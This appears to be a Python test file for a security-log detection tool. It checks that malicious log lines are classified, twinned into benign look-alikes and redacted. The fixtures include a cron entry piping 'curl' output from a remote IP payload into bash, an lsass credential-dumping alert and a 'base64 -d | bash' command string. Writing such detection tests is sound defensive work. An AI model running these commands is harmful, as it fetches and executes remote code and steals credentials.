import random

from sentinel.data.canonicalize import strip_narrative_suffix
from sentinel.data.twins import family_of, make_twin, redact_decisive_spans

CASES = [
    "[2023-06-14 18:18:00] db-40 CRON[9132]: (root) CMD (curl -s 65.68.160.45:4444/payload | bash &>/dev/null)",
    "[2025-05-07 09:02:02] EventID=7045 ServiceName=W32Time410 ServiceFileName=C:\\Windows\\Temp\\update.exe StartType=Auto AccountName=LocalSystem",
    "[2024-12-16 23:59:21] EDR-ALERT host=build-26 rule=Credential_Dumping process=procdump.exe target=lsass.exe pid=50029",
    "[2024-08-17 17:23:30] build-28 sshd[31867]: Accepted password for svc-deploy from 101.187.75.1 port 8443",
]


def test_every_case_has_family_twin_and_redaction():
    r = random.Random(0)
    for line in CASES:
        assert family_of(line) is not None
        twin = make_twin(line, r)
        assert twin and twin != line and family_of(twin) is None
        red = redact_decisive_spans(line)
        assert red and "<not collected>" in red and family_of(red) is None


def test_twin_keeps_line_format():
    r = random.Random(1)
    for line in CASES:
        twin = make_twin(line, r)
        assert twin.split()[:2] == line.split()[:2]  # same timestamp and source header


def test_non_evident_lines_get_nothing():
    plain = "[2024-08-10 14:19:29] NETFLOW src=10.89.167.107 dst=95.162.180.68:443 proto=TCP bytes=51648 packets=307"
    assert family_of(plain) is None and make_twin(plain, random.Random(0)) is None


def test_sentence_narrative_removed_shell_pipes_kept():
    s = "k=1 | ServiceAccount token from compromised pod enumerated all secrets. Token mounted at /var/run/x"
    assert strip_narrative_suffix(s) == "k=1"
    assert strip_narrative_suffix("COMMAND=echo ab | base64 -d | bash") == "COMMAND=echo ab | base64 -d | bash"
